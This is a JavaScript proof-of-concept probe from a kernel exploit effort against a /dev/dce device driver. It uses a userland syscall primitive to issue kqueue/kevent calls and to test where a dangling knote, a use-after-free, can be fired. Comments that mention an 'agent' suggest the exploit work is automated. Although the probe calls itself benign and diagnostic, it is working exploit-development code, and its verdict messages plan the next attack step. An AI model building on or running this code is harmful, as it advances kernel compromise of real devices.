// F7 FINDKN CONTROL (diagnostic, non-destructive): Stage-3 saw EV_ADD attach (ret 0) but a later
// EV_DELETE (same ident+filter, AFTER close) return -1 without firing. Static trace (agent a9d8bb) ruled
// out ident-rewrite and showed the softc dtor doesn't drop the O+0x30 knote and close(dce) isn't
// knote_fdclose (f_isfd=0). So the findkn miss is either (A) the knote was never hash-resident under
// (0x6000000000001,-13) — then the "2nd-kevent re-touch" fire route is invalid entirely — or (B) the cdev
// close chain (devfs d_close / selinfo drain at [O+8]+0x48) drops it earlier, so deterministic post-close
// fire is impossible and we must fire before close completes. This probe does EV_ADD then EV_ENABLE then
// EV_DELETE on the SAME key with NO intervening close (O stays live, kl_lock is the real mtx = benign).
//   r_del==0 here (vs -1 with close) => (B) close removes it.  r_del==-1 here => (A) never hash-resident.
//   r_enable tells us whether the re-touch findkn+lock path returns cleanly on a live knote.
// Does NOT reopen /dev/dce, does NOT close dce (process exit cleans up). Pure benign. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_OPEN = 0x5, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, EV_ENABLE = 0x0004, SEL = 6;

let st = null;

function poc_run() {
  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const IDENT = (BigInt(SEL) << 48n) | 1n;
  const mk = (flags) => { const k = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(k + i, 0n); write64(k + 0x00, IDENT); write16(k + 0x08, DCE_FILTER); write16(k + 0x0a, flags); return k; };
  const kadd = mk(EV_ADD), kena = mk(EV_ENABLE), kdel = mk(EV_DELETE);

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  const kq = poc_syscall(SYS_KQUEUE, []);
  const add = poc_syscall(SYS_KEVENT, [0, kadd, 1, 0, 0, 0]);
  const ena = poc_syscall(SYS_KEVENT, [0, kena, 1, 0, 0, 0]);
  const del = poc_syscall(SYS_KEVENT, [0, kdel, 1, 0, 0, 0]);
  kq.forward = [{ to: add, arg: 0 }, { to: ena, arg: 0 }, { to: del, arg: 0 }];

  const s_op = re(op); const s_kq = re(kq); const s_add = re(add); const s_ena = re(ena); const s_del = re(del);
  st = { op: s_op, kq: s_kq, add: s_add, ena: s_ena, del: s_del };
  return seq;
}

function poc_main() {
  if (!st) { beacon('FINDKN', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  beacon('FINDKN', `open=${slot(st.op)} kq=${slot(st.kq)} EV_ADD=${slot(st.add)} EV_ENABLE=${slot(st.ena)} EV_DELETE=${slot(st.del)} (no close)`);
  flush_beacons();
  const add = slot(st.add), del = slot(st.del);
  let v;
  if (add !== 0) v = `EV_ADD itself failed (${add}) — attach precondition broke this run; can't judge findkn.`;
  else if (del === 0) v = `EV_DELETE=0 WITHOUT close => knote IS hash-resident; the -1 under Stage-3 means the CDEV CLOSE CHAIN drops it (hypothesis B). Deterministic post-close EV_DELETE fire is impossible — must fire via a live op BEFORE close completes (race the close, or fire from the device side).`;
  else v = `EV_DELETE=${del} even WITHOUT close => knote NOT hash-resident under (ident,filter) (hypothesis A). The kq-side re-touch fire route is invalid; need a device-side knlist op to reach the dangling O+0x30. EV_ENABLE=${slot(st.ena)}.`;
  beacon('FINDKN', `VERDICT ${v}`);
  flush_beacons();
}
